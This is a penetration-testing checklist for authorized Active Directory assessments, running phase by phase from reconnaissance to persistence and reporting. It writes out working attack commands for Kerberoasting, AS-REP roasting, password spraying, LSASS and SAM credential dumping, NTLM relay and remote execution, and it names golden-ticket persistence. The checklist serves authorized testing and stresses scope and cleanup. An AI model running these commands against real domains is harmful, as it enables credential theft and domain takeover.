---
title: "Active Directory Attack Checklist"
description: "A phase-by-phase checklist for authorized Active Directory assessments, from reconnaissance through persistence and reporting."
category: "active-directory"
date: 2026-03-14
tags: ["active-directory", "checklist", "red-team"]
featured: false
draft: false
---

This checklist is for authorized vulnerability assessment and penetration testing only. Confirm the rules of engagement, scope, testing windows and any prohibited techniques before you begin. Prefer non-destructive validation, document every action, and get explicit approval before touching domain controllers or persistence mechanisms. If a test could interrupt authentication or replication, schedule it with the client and have a rollback plan.

## Reconnaissance

- Confirm in-scope domains, IP ranges and excluded hosts.
- Map the network and identify live services:

```bash
nmap -sS -p- <SUBNET>
nmap -sV --script=ldap*,smb* -p 53,88,135,139,389,445,636,5985 <SUBNET>
```

- Enumerate domain structure and trusts:

```powershell
Get-ADDomain
Get-ADForest
nltest /domain_trusts /all_trusts /v
```

- Check DNS, zone transfers and naming context exposure:

```bash
dig AXFR corp.local @<DC-IP>
nslookup -type=any corp.local
```

- List SMB shares and SYSVOL content:

```bash
smbclient -N -L //<HOST>
crackmapexec smb <HOST> --shares
```

- Review GPOs and SYSVOL scripts for credentials, deployment files and writable paths.
- Build a user list from public sources and validate it carefully against authentication logs.

## Initial Access

- Test AS-REP roasting for accounts without Kerberos preauthentication:

```bash
GetNPUsers.py corp.local/ -usersfile users.txt -dc-ip <DC-IP> -no-pass
```

- Test Kerberoasting against service accounts with SPNs:

```bash
GetUserSPNs.py 'corp.local/user:$PASSWORD' -dc-ip <DC-IP> -request
```

- Spray a small set of likely passwords while respecting the lockout policy:

```bash
crackmapexec smb <DC-IP> -u users.txt -p '$PASSWORD' --continue-on-success
```

- Capture broadcast name-resolution traffic with Responder on an authorized segment.
- Look for anonymous SMB and LDAP access, default appliance credentials, and exposed configuration pages.
- Search readable shares for credentials and deployment scripts, using targeted patterns rather than mass downloads.

## Credential Access

- Dump local secrets only on approved hosts:

```powershell
procdump.exe -ma lsass.exe lsass.dmp
secretsdump.py 'corp.local/user:$PASSWORD@<HOST>'
```

- Check Credential Manager and the registry hives for stored material:

```powershell
cmdkey /list
reg save HKLM\SAM sam.hiv
reg save HKLM\SYSTEM system.hiv
```

- Review GPP XML in SYSVOL for historical `cpassword` exposure.
- Test NTLM relay paths only where signing is not enforced and the scope allows it:

```bash
ntlmrelayx.py -tf targets.txt -smb2support
```

- Capture and crack NetNTLMv2 hashes only from traffic generated during the engagement; purge captured material at close-out.

## Privilege Escalation

- Enumerate local service weaknesses on approved footholds:

```powershell
sc qc <SERVICE>
accesschk.exe -uwcqv "Everyone" *
```

- Check for unquoted service paths, weak service ACLs, writable scheduled tasks and AlwaysInstallElevated.
- Review AD ACLs for paths to privileged objects:

```powershell
Get-ObjectAcl -SamAccountName <USER> -ResolveGUIDs
```

- Look for `GenericAll`, `GenericWrite`, `WriteDACL`, `WriteOwner`, `ForceChangePassword` and `AddMember` edges in BloodHound.
- Enumerate delegation on users and computers. Validate constrained and unconstrained delegation findings with a harmless target service.
- Enumerate AD CS templates and enrollment rights with Certipy; treat ESC findings as high impact and confirm with the client before requesting certificates:

```bash
certipy find -u 'LAB\user@corp.local' -p '$PASSWORD' -dc-ip <DC-IP>
```

- Check for password changes via `ForceChangePassword`, but avoid locking out real users.

## Lateral Movement

- Map local administrator rights and sessions before attempting remote execution.
- Prefer the least disruptive protocol that proves access.

```bash
evil-winrm -i <HOST> -u <USER> -p '$PASSWORD'
wmiexec.py 'corp.local/user:$PASSWORD@<HOST>'
```

- Test PsExec-style execution only where service creation is acceptable:

```bash
psexec.py 'corp.local/user:$PASSWORD@<HOST>'
```

- Use pass-the-hash or pass-the-ticket only with explicit approval, and prefer read-only commands.
- Verify access to Tier 0 systems with minimal commands such as `whoami` and `hostname`.
- Record every host touched, the account used and the timestamp.

## Persistence

Persistence validates detection and recovery but carries the highest operational risk. Obtain written approval and define removal steps in advance.

- Demonstrate a benign scheduled task or service and document its artifacts.
- For AD persistence, test and remove:

  - AdminSDHolder ACL modification
  - SID history injection or a DCShadow demonstration — only in an isolated lab
  - Golden or silver ticket demonstration with a short validity window

- For every persistence test, record the exact cleanup command and verify removal.
- Never leave forged tickets, added group members or modified ACLs behind without the client's knowledge.

## Reporting and close-out

- Map each finding to impact, evidence and a specific remediation.
- Include detection opportunities for blue teams: event IDs, log sources and expected telemetry.
- Return the environment to its original state and confirm with the client.
- Securely delete captured hashes, tickets and extracted data according to the engagement agreement.

## Key takeaways

A checklist is a guardrail, not a script. The most valuable assessments chain small findings into a clear attack path, prove impact safely, and leave defenders with something they can detect and fix. Authorization, minimal disruption and clean evidence handling matter as much as the techniques themselves.
